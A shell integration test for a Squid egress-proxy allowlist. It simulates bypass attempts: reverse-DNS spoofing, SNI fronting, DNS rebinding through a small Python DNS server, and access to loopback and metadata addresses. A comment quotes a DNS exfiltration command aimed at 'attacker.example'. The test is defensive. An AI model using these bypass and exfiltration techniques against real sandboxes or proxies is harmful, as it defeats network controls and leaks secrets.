#!/bin/sh
# Integration test of the proxy allowlist with a real Squid: runs
# proxy/squid.conf and proxy/reload-allowlist.sh against a local DNS server
# and checks what gets through.
#
# Needs root (ports 53, 80 and 443, and test addresses on the loopback
# device), a squid built with OpenSSL (Debian/Ubuntu: package squid-openssl),
# dnsmasq, curl, openssl, ip (iproute2) and python3:  sudo scripts/test-proxy.sh
#
# The web servers listen on addresses of 198.51.100.0/24 (reserved for
# documentation, never routed), which the script adds to the loopback device
# and removes again: the proxy refuses real loopback addresses as a target.
#
# What it checks:
#   - an allowlisted name is allowed, another name is denied
#   - a URL with an IP address is denied even if the REVERSE DNS of that
#     address names an allowlisted host. Without "dstdomain -n" Squid looks up
#     the PTR record and compares it with the allowlist, so anyone who
#     controls the reverse DNS of an address could name it "pypi.org".
#   - the same for a host:port entry and for a project allowlist
#   - a denied name is never resolved: no DNS query for it reaches the DNS
#     server (else "curl http://<secret>.attacker.example/" leaks the secret
#     to the attacker's DNS server although the request gets a 403), while
#     IP, IP:port and project IP entries keep working
#   - a refused CONNECT is answered with a 403, not with a certificate
#   - the name in the TLS handshake (SNI) of a CONNECT has to be allowed too:
#     the web server here answers for every name, like a CDN that hosts an
#     allowlisted host and others behind one address. Another name is cut off
#     before it reaches the server, and it is never resolved. So is a tunnel
#     that does not start with a TLS handshake.
#   - a request from the address that proxy, fetcher or LLM gateway have in
#     a session network gets nothing, not even what every session may reach:
#     the proxy serves the sandbox, not the containers next to it
#   - an allowlisted name that points to a loopback or link-local address
#     or into a network this machine is attached to gets nothing, over HTTP
#     and in a tunnel, and neither does such an address on a list. A name
#     with one good and one such address gets nothing either. A name whose
#     DNS answers differently the second time (TTL 0) is connected to at the
#     address that was checked.
#   - the same for IPv6 (skipped where the kernel has none): a name with only
#     an IPv6 address gets through, one that points to ::1, to a metadata
#     endpoint or into an IPv6 network of this machine does not
#   - the computer itself by its names in a container (host.docker.internal
#     and relatives): refused although the name is on a list, without a DNS
#     question for it, and so is another allowlisted name that points at
#     the address behind such a name, and that address itself
#   - the check `ocbox doctor` makes: a CONNECT to an allowlisted name that
#     does not exist, with another name in the handshake, is cut off before
#     the proxy looks for the host, and the proxy log says "terminate" and
#     the name (doctor reads that line)
set -eu
repo=$(cd "$(dirname "$0")/.." && pwd)
for tool in squid dnsmasq curl openssl python3 ip; do
  command -v "$tool" >/dev/null || { echo "missing: $tool" >&2; exit 2; }
done
[ "$(id -u)" = 0 ] || { echo "run as root (sudo $0)" >&2; exit 2; }
squid -v | grep -q -e '--with-openssl' || { echo "this squid is built without OpenSSL (Debian/Ubuntu: apt install squid-openssl)" >&2; exit 2; }

dns=127.0.0.2         # test DNS server
net=198.51.100        # the "internet" of this test, on the loopback device
web=$net.3            # "allowed.test"; its PTR says allowed.test too
ptr=$net.4            # PTR allowed.test, PTR-only: no name on any list points here
ptrhp=$net.5          # PTR hostport.test (host:port entry)
ptrproj=$net.6        # PTR project.test (project allowlist)
ipent=$net.7          # IP entry of the global allowlist
iphp=$net.8           # IP:port entry (port 80)
ipproj=$net.9         # IP entry of the project allowlist
infra=127.0.0.20      # address of the fetcher in the session network
loop=127.0.0.30       # a service on a loopback address; local*.test point here
loopent=127.0.0.31    # a loopback address that is on the allowlist itself
linklocal=169.254.169.254
hostaddr=$net.10      # what host.docker.internal is for the proxy container (HOST_ADDRS of the reload)
web6=2001:db8:51::3   # "v6.test", also on the loopback device (the range is reserved for documentation)
own6=fd51:100:64::1   # an address of this machine in an IPv6 network, on a device of its own
own6dev=ocboxtest0
port=3199             # the proxy under test
# an address of this machine in a network it is attached to (not loopback):
# what the network of another session is for the proxy container
own=$(ip -4 -o addr show scope global | awk '$2 != "lo" { sub(/\/.*/, "", $4); print $4; exit }')

tmp=$(mktemp -d)
chmod 755 "$tmp"
pids=""
added=""
v6=""
cleanup() {
  for p in $pids; do kill "$p" 2>/dev/null || true; done
  for a in $added; do ip addr del "$a/32" dev lo 2>/dev/null || true; done
  if [ -n "$v6" ]; then
    ip -6 addr del "$web6/128" dev lo 2>/dev/null || true
    ip link del "$own6dev" 2>/dev/null || true
  fi
  rm -r -f -- "$tmp"
}
trap cleanup EXIT
for a in $web $ptr $ptrhp $ptrproj $ipent $iphp $ipproj $hostaddr; do
  ip addr add "$a/32" dev lo || { echo "cannot add the test address $a to the loopback device (needs root with CAP_NET_ADMIN)" >&2; exit 2; }
  added="$added $a"
done
if [ -d /proc/sys/net/ipv6 ] && [ "$(cat /proc/sys/net/ipv6/conf/lo/disable_ipv6)" = 0 ]; then
  v6=1
  ip -6 addr add "$web6/128" dev lo nodad
  ip link add "$own6dev" type dummy
  ip link set "$own6dev" up
  ip -6 addr add "$own6/64" dev "$own6dev" nodad
fi

mkdir "$tmp/www" "$tmp/allow" "$tmp/projects" "$tmp/sessions" "$tmp/out"
echo ok > "$tmp/www/index.html"
printf 'allowed.test\nhostport.test:80\ntlsport.test:8443\nallowed-1.ocbox-doctor.invalid\n%s\n%s:80\n' $ipent $iphp > "$tmp/allow/test.txt"
# names and addresses the proxy must refuse although they are on a list
printf 'local.test\nlocal-port.test:80\nlinklocal.test\nmixed.test\nown.test\n.rebind.test\n%s\n%s:80\n%s\n' $loopent $loopent "${own:-$loopent}" > "$tmp/allow/local.txt"
# the computer itself: its names (they point to the good web server here, so
# only the rule for the names can refuse them), a name that points at its
# address, and that address
printf 'host.docker.internal\n.containers.internal\nhostalias.test\n%s\n' $hostaddr > "$tmp/allow/host.txt"
# names with an IPv6 address
printf 'v6.test\nlocal6.test\nmetadata6.test\nmixed6.test\nown6.test\n' > "$tmp/allow/ipv6.txt"
printf 'project.test\nlocal-project.test\n%s\n' $ipproj > "$tmp/projects/proj-1.txt"
echo "127.0.0.0/8 proj-1 $infra,not-an-address" > "$tmp/sessions/s1.txt"
# a session without a project list: its addresses count as well
echo "127.0.0.0/8 no-list 127.0.0.21" > "$tmp/sessions/s2.txt"

dnsmasq --keep-in-foreground --no-resolv --no-hosts --listen-address=$dns --bind-interfaces \
  --log-queries --log-facility="$tmp/dns.log" \
  --address=/allowed.test/$web --address=/hostport.test/$web --address=/project.test/$web \
  --address=/tlsport.test/$web --address=/later.test/$web \
  --address=/local.test/$loop --address=/local-port.test/$loop --address=/local-project.test/$loop \
  --address=/linklocal.test/$linklocal --address=/own.test/"${own:-$loop}" \
  --address=/host.docker.internal/$web --address=/host.containers.internal/$web --address=/hostalias.test/$hostaddr \
  --host-record=mixed.test,$web --host-record=mixed.test,$loop \
  --address=/v6.test/$web6 --address=/local6.test/::1 --address=/metadata6.test/fd00:ec2::254 \
  --address=/own6.test/$own6 --host-record=mixed6.test,$web,$own6 \
  --server=/rebind.test/$dns#5354 \
  --ptr-record=3.100.51.198.in-addr.arpa,allowed.test \
  --ptr-record=4.100.51.198.in-addr.arpa,allowed.test \
  --ptr-record=5.100.51.198.in-addr.arpa,hostport.test \
  --ptr-record=6.100.51.198.in-addr.arpa,project.test >"$tmp/dnsmasq.log" 2>&1 &
pids="$pids $!"
for ip in $web $ptr $ptrhp $ptrproj $ipent $iphp $ipproj ${v6:+$web6}; do
  (cd "$tmp/www" && exec python3 -m http.server 80 --bind "$ip") >/dev/null 2>&1 &
  pids="$pids $!"
done
# the services the proxy must not reach write down every request
: > "$tmp/local.log"
for ip in $loop $loopent $own $hostaddr ${v6:+::1 $own6}; do
  (cd "$tmp/www" && exec python3 -m http.server 80 --bind "$ip") >>"$tmp/local.log" 2>&1 &
  pids="$pids $!"
done

# DNS for *.rebind.test: the first question for a name gets the address of
# the web server, every later one a loopback address, with a TTL of 0. What
# an attacker's DNS server does to get past a check of the address.
cat > "$tmp/rebind.py" <<'EOF'
import socket, struct, sys

first, later, log = sys.argv[2], sys.argv[3], sys.argv[4]
asked = {}
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind((sys.argv[1], 5354))
while True:
    q, peer = s.recvfrom(512)
    end = 12
    while q[end]:
        end += q[end] + 1
    name, qtype = q[12:end + 1], struct.unpack(">H", q[end + 1:end + 3])[0]
    question = q[12:end + 5]
    answer = b""
    if qtype == 1:
        n = asked[name] = asked.get(name, 0) + 1
        addr = first if n == 1 else later
        with open(log, "a") as f:
            f.write("A #%d -> %s\n" % (n, addr))
        answer = b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 0, 4) + socket.inet_aton(addr)
    s.sendto(q[:2] + struct.pack(">HHHHH", 0x8580, 1, 1 if answer else 0, 0, 0) + question + answer, peer)
EOF
: > "$tmp/rebind.log"
python3 "$tmp/rebind.py" $dns $web $loop "$tmp/rebind.log" >/dev/null 2>&1 &
pids="$pids $!"

# TLS server that answers for every name and writes down the names it was
# asked for (one certificate for all: the checks below run curl with -k)
cat > "$tmp/tls.py" <<'EOF'
import http.server, ssl, sys

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Length", "3")
        self.end_headers()
        self.wfile.write(b"ok\n")

    def log_message(self, *args):
        pass

def seen(sock, name, ctx):
    with open(sys.argv[4], "a") as f:
        f.write("sni=%s\n" % name)

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(sys.argv[3])
ctx.sni_callback = seen
srv = http.server.ThreadingHTTPServer((sys.argv[1], int(sys.argv[2])), Handler)
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
srv.serve_forever()
EOF
# the certificate of the web servers, and the one of the proxy's ssl-bump
# port as proxy/entrypoint.sh creates it
for f in "$tmp/web.pem" "$tmp/out/tls.pem"; do
  openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj "/CN=test" -keyout "$f" -out "$f" 2>/dev/null
done
: > "$tmp/sni.log"
for addr in "$web 443" "$web 8443" "$ipent 443"; do
  # shellcheck disable=SC2086
  python3 "$tmp/tls.py" $addr "$tmp/web.pem" "$tmp/sni.log" >/dev/null 2>&1 &
  pids="$pids $!"
done
# TLS on the addresses the proxy must not reach, with a log of its own
: > "$tmp/local-sni.log"
for ip in $loop $loopent $own $hostaddr; do
  python3 "$tmp/tls.py" "$ip" 443 "$tmp/web.pem" "$tmp/local-sni.log" >/dev/null 2>&1 &
  pids="$pids $!"
done

reload() {
  ALLOWLIST_DIRS="$tmp/allow" PROJECT_DIR="$tmp/projects" SESSION_DIR="$tmp/sessions" ALLOWLIST_OUT="$tmp/out" \
    SQUID_CONF="$tmp/squid.conf" HOST_ADDRS="$hostaddr" sh "$repo/proxy/reload-allowlist.sh"
}
reload >/dev/null
cp "$repo/proxy/tls-name.sh" "$tmp/tls-name"
sed -e "s#/run/squid#$tmp/out#g" -e "s#/usr/local/bin/tls-name#$tmp/tls-name#" -e "s#^http_port 3128 #http_port 127.0.0.1:$port #" \
    -e "s#stdio:/dev/stdout#stdio:$tmp/squid.log#" "$repo/proxy/squid.conf" > "$tmp/squid.conf"
echo "dns_nameservers $dns" >> "$tmp/squid.conf"
chmod -R a+rwX "$tmp"
squid -N -f "$tmp/squid.conf" >"$tmp/squid.out" 2>&1 &
pids="$pids $!"

i=0
until curl -s -o /dev/null -m 2 --noproxy '' -x "http://127.0.0.1:$port" "http://denied.test/"; do
  i=$((i + 1))
  [ "$i" -lt 30 ] || { echo "squid did not start:" >&2; cat "$tmp/squid.out" >&2; exit 1; }
  sleep 1
done

fail=0
check() { # check <want http code> <url> <what>
  got=$(curl -s -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "$2" || true)
  if [ "$got" = "$1" ]; then
    echo "ok    $got  $3"
  else
    echo "FAIL  $got (want $1)  $3  [$2]"
    fail=1
  fi
}
check 200 "http://allowed.test/"   "allowlisted name"
check 200 "http://hostport.test/"  "allowlisted host:port"
check 200 "http://project.test/"   "host of the project allowlist"
check 403 "http://denied.test/"    "name that is not on the list"
check 403 "http://$web/"           "IP address of an allowlisted host (the list holds names)"
check 403 "http://$ptr/"           "IP address whose reverse DNS names an allowlisted host"
check 403 "http://$ptrhp/"         "IP address whose reverse DNS names a host:port entry"
check 403 "http://$ptrproj/"       "IP address whose reverse DNS names a project host"
check 200 "http://$ipent/"         "IP entry"
check 200 "http://$iphp/"          "IP:port entry"
check 200 "http://$ipproj/"        "IP entry of the project allowlist"
check 403 "http://leak-http.denied.test/"      "denied name (HTTP)"
check 403 "http://leak-port.denied.test:80/"   "denied name on the port of an IP:port entry"

# From the address of the fetcher in a session network: nothing, whatever
# the lists of that session and the global one allow.
from() { # from <address> <want http code> <url> <what>
  got=$(curl -s -o /dev/null -m 15 --interface "$1" --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "$3" || true)
  if [ "$got" = "$2" ]; then
    echo "ok    $got  $4"
  else
    echo "FAIL  $got (want $2)  $4  [$3 from $1]"
    fail=1
  fi
}
from $infra 403 "http://allowed.test/"  "allowlisted name, asked from the fetcher's address in a session network"
from $infra 403 "http://project.test/"  "project host, asked from the fetcher's address"
from $infra 403 "http://$ipent/"        "IP entry, asked from the fetcher's address"
from 127.0.0.21 403 "http://allowed.test/" "allowlisted name, from such an address of a session without a project list"
from 127.0.0.22 200 "http://allowed.test/" "allowlisted name, from another address of the session (the sandbox)"
got=$(curl -sk -o /dev/null -m 15 --interface $infra --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "https://allowed.test/" || true)
if [ "$got" = 200 ]; then
  echo "FAIL  an allowlisted name over TLS came through from the fetcher's address"
  fail=1
else
  echo "ok    $got  allowlisted name over TLS, asked from the fetcher's address"
fi

# CONNECT: the proxy's answer is in http_connect. A refused one is a 403, the
# proxy must not answer 200 and serve an error with its own certificate.
connect() { # connect <want http_connect code> <url> <what>
  got=$(curl -sk -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_connect}' "$2" || true)
  if [ "$got" = "$1" ]; then
    echo "ok    $got  $3"
  else
    echo "FAIL  $got (want $1)  $3  [$2]"
    fail=1
  fi
}
connect 403 "https://leak-connect.denied.test/" "denied name (CONNECT)"
connect 403 "https://allowed.test:8443/"        "allowlisted name on another port (CONNECT)"
connect 403 "https://tlsport.test/"             "host:port entry on port 443 (CONNECT)"
connect 403 "https://$web/"                     "IP address of an allowlisted host (CONNECT)"

# TLS through the proxy. "--connect-to" makes curl ask the proxy for one host
# (CONNECT) and the server in the tunnel for another (SNI).
tls() { # tls <pass|cut> <what> <curl arguments>
  want=$1 what=$2
  shift 2
  got=$(curl -sk -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "$@" || true)
  if { [ "$want" = pass ] && [ "$got" = 200 ]; } || { [ "$want" = cut ] && [ "$got" = 000 ]; }; then
    echo "ok    $got  $what"
  else
    echo "FAIL  $got (want $want)  $what  [$*]"
    fail=1
  fi
}
tls pass "TLS to an allowlisted name"                   "https://allowed.test/"
tls pass "TLS to a host of the project allowlist"       "https://project.test/"
tls pass "TLS to a host:port entry"                     "https://tlsport.test:8443/"
tls pass "TLS to an IP entry"                           "https://$ipent/"
tls pass "TLS to an IP entry, any name (the entry names the address)" \
  "https://sni-ip.other.test/" --connect-to "sni-ip.other.test:443:$ipent:443"
tls pass "TLS name of another allowlisted host" \
  "https://project.test/" --connect-to "project.test:443:allowed.test:443"
tls cut  "TLS name that is not on the list (CONNECT to an allowlisted host)" \
  "https://sni-front.denied.test/" --connect-to "sni-front.denied.test:443:allowed.test:443"
tls cut  "TLS name that is not on the list (CONNECT to a host:port entry)" \
  "https://sni-port.denied.test:8443/" --connect-to "sni-port.denied.test:8443:tlsport.test:8443"
tls cut  "TLS name that is only allowed on 80/443, on the port of a host:port entry" \
  "https://allowed.test:8443/" --connect-to "allowed.test:8443:tlsport.test:8443"
tls cut  "TLS name of a host:port entry on port 443" \
  "https://tlsport.test/" --connect-to "tlsport.test:443:allowed.test:443"
# what `ocbox doctor` does (doctorScript, tlsNameVerdict in internal/oc): the
# allowlisted host does not exist, the proxy answers the CONNECT and cuts the
# handshake off without looking for it
got=$(curl -sk -o /dev/null -m 15 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_connect}/%{http_code}' \
  --connect-to "other-1.ocbox-doctor.invalid:443:allowed-1.ocbox-doctor.invalid:443" "https://other-1.ocbox-doctor.invalid/" || true)
if [ "$got" = 200/000 ] && grep -q ' CONNECT allowed-1\.ocbox-doctor\.invalid:443 [^ ]* terminate other-1\.ocbox-doctor\.invalid$' "$tmp/squid.log"; then
  echo "ok    cut  the check of ocbox doctor: other TLS name, and the log line doctor reads"
else
  echo "FAIL  '$got'  the check of ocbox doctor: other TLS name, and the log line doctor reads"
  grep 'ocbox-doctor' "$tmp/squid.log" || true
  fail=1
fi
# -p: curl tunnels plain HTTP through a CONNECT
tls cut  "tunnel that does not start with a TLS handshake"  -p "http://allowed.test/"
# a handshake without a name: cut off for a name entry (the server could pick
# the site by the Host header of the encrypted request), fine for an IP entry
noname() { # noname <CONNECT target> : first line of the answer in the tunnel
  python3 - "$port" "$1" <<'EOF' 2>/dev/null || true
import socket, ssl, sys
s = socket.create_connection(("127.0.0.1", int(sys.argv[1])), timeout=15)
s.sendall(("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (sys.argv[2], sys.argv[2])).encode())
if b" 200 " in s.recv(4096):
    t = ssl._create_unverified_context().wrap_socket(s)  # no server_hostname: no SNI
    t.sendall(b"GET / HTTP/1.0\r\n\r\n")
    print(t.recv(4096).split(b"\r\n")[0].decode())
EOF
}
got=$(noname "$ipent:443")
case "$got" in
  *" 200 "*) echo "ok    200  TLS without a name to an IP entry" ;;
  *) echo "FAIL  '$got'  TLS without a name to an IP entry"; fail=1 ;;
esac
cp "$tmp/sni.log" "$tmp/sni.log.before"
for target in allowed.test:443 project.test:443 tlsport.test:8443; do
  got=$(noname "$target")
  if [ -z "$got" ]; then echo "ok    cut  TLS without a name to $target"; else echo "FAIL  '$got'  TLS without a name to $target"; fail=1; fi
done
cmp -s "$tmp/sni.log" "$tmp/sni.log.before" || { echo "FAIL  a handshake without a name reached the web server"; fail=1; }

# the web server was never asked for a refused name, but for the others (so
# the log works and the handshakes above really carried their names)
if grep 'denied\.test' "$tmp/sni.log"; then
  echo "FAIL  a refused TLS name reached the web server, see above"
  fail=1
else
  echo "ok    no refused TLS name reached the web server"
fi
for name in allowed.test project.test tlsport.test sni-ip.other.test None; do
  grep -qx "sni=$name" "$tmp/sni.log" || { echo "FAIL  the web server did not see the TLS name $name"; fail=1; }
done

# Addresses the proxy never connects to, whatever is on the lists.
check 403 "http://local.test/"          "allowlisted name that points to a loopback address"
check 403 "http://local-port.test/"     "host:port entry that points to a loopback address"
check 403 "http://local-project.test/"  "project host that points to a loopback address"
check 403 "http://linklocal.test/"      "allowlisted name that points to a link-local address"
# on a cloud machine something answers at that address, possibly with a 403
# of its own: the refusal has to be the proxy's
if grep -q ' TCP_DENIED/403 GET http://linklocal\.test/ ' "$tmp/squid.log"; then
  echo "ok    the proxy itself refused the link-local address"
else
  echo "FAIL  the 403 for the link-local address did not come from the proxy"; fail=1
fi
check 403 "http://mixed.test/"          "allowlisted name with a good and a loopback address"
check 403 "http://$loopent/"            "loopback address that is on the list itself"
check 403 "http://$loopent:80/"         "loopback address with port that is on the list itself"
connect 403 "https://$loopent/"         "loopback address that is on the list itself (CONNECT)"
tls cut "TLS to an allowlisted name that points to a loopback address"      "https://local.test/"
tls cut "TLS to a project host that points to a loopback address"           "https://local-project.test/"
tls cut "TLS to an allowlisted name with a good and a loopback address"     "https://mixed.test/"
if [ -n "$own" ]; then
  check 403 "http://own.test/"    "allowlisted name that points into a network of this machine ($own)"
  check 403 "http://$own/"        "address in a network of this machine that is on the list itself"
  tls cut "TLS to an allowlisted name that points into a network of this machine" "https://own.test/"
else
  echo "skip        no network besides loopback here: the check of the proxy's own networks did not run"
fi
if [ -n "$v6" ]; then
  check 200 "http://v6.test/"         "allowlisted name that has only an IPv6 address"
  check 403 "http://local6.test/"     "allowlisted name that points to ::1"
  check 403 "http://metadata6.test/"  "allowlisted name that points to a metadata endpoint with an IPv6 address"
  check 403 "http://own6.test/"       "allowlisted name that points into an IPv6 network of this machine"
  check 403 "http://mixed6.test/"     "allowlisted name with a good IPv4 address and such an IPv6 address"
else
  echo "skip        no IPv6 in this kernel: the checks for IPv6 addresses did not run"
fi
# The computer itself, as a container sees it: its names are refused, and
# so is the address behind them, by whatever name.
check 403 "http://host.docker.internal/"       "host.docker.internal although it is on the list"
check 403 "http://host.containers.internal/"   "a name of the computer under an allowlisted wildcard"
connect 403 "https://host.docker.internal/"    "host.docker.internal although it is on the list (CONNECT)"
check 403 "http://hostalias.test/"             "allowlisted name that points at the address of host.docker.internal"
check 403 "http://$hostaddr/"                  "the address of host.docker.internal that is on the list itself"
tls cut "TLS to an allowlisted name that points at the address of host.docker.internal" "https://hostalias.test/"
# DNS that answers differently the second time: the proxy connects to the
# address it checked, also for the next request within the minute
check 200 "http://http.rebind.test/"  "name whose DNS changes its answer after the check (first request)"
check 200 "http://http.rebind.test/"  "the same name again: still the address that was checked"
tls pass  "TLS to a name whose DNS changes its answer after the check" "https://tls.rebind.test/"
if [ "$(grep -c '^A #1 ' "$tmp/rebind.log")" = 2 ] && ! grep -q -v '^A #1 ' "$tmp/rebind.log"; then
  echo "ok    one DNS question per name: the answer that was checked is the one used"
else
  echo "FAIL  the proxy asked again for a name it had checked:"; cat "$tmp/rebind.log"; fail=1
fi
if grep -q '"GET ' "$tmp/local.log" || [ -s "$tmp/local-sni.log" ]; then
  echo "FAIL  a request reached a service on an address the proxy must not connect to:"
  cat "$tmp/local.log" "$tmp/local-sni.log"
  fail=1
else
  echo "ok    nothing reached the services on loopback, own addresses and the address of the computer itself"
fi

# A reload while Squid runs (what `ocbox allow` and every session start do):
# a new entry counts at once.
check 403 "http://later.test/" "name that is not on the list yet"
echo "later.test" >> "$tmp/allow/test.txt"
reload >/dev/null 2>&1
i=0
until [ "$(curl -s -o /dev/null -m 5 --noproxy '' -x "http://127.0.0.1:$port" -w '%{http_code}' "http://later.test/")" = 200 ] || [ "$i" -ge 10 ]; do
  i=$((i + 1))
  sleep 1
done
check 200 "http://later.test/" "the same name after it was added and the lists were loaded again"
check 403 "http://local.test/" "after the reload: allowlisted name that points to a loopback address"
# A config Squid cannot read: Squid would end itself over it, for every
# session. The reload refuses, and Squid keeps running with what it has.
cp "$tmp/squid.conf" "$tmp/squid.conf.good"
echo "acl broken dst 999.9.9.9" >> "$tmp/squid.conf"
if reload >"$tmp/reload.out" 2>&1; then
  echo "FAIL  a reload with a config Squid cannot read went through"; fail=1
elif grep -q 'nothing changed' "$tmp/reload.out"; then
  echo "ok    a reload with a config Squid cannot read is refused"
else
  echo "FAIL  the reload failed without saying why:"; cat "$tmp/reload.out"; fail=1
fi
cat "$tmp/squid.conf.good" > "$tmp/squid.conf"
sleep 1
check 200 "http://allowed.test/" "the proxy still serves after the refused reload"

# no DNS query for any denied name (the start loop above asked for one too)
sleep 1
if grep -i -e 'query\[.*denied\.test' -e 'query\[.*ocbox-doctor' -e 'query\[.*docker\.internal' -e 'query\[.*containers\.internal' "$tmp/dns.log"; then
  echo "FAIL  the proxy resolved denied names (DNS exfiltration), see above"
  fail=1
else
  echo "ok    no DNS query for denied names"
fi
grep -q 'query\[.*allowed\.test' "$tmp/dns.log" || { echo "FAIL  no DNS query in the log at all (dnsmasq logging broken?)"; fail=1; }
[ "$fail" = 0 ] || { echo "--- squid log:"; cat "$tmp/squid.log" 2>/dev/null; exit 1; }
echo "proxy allowlist: all checks passed"
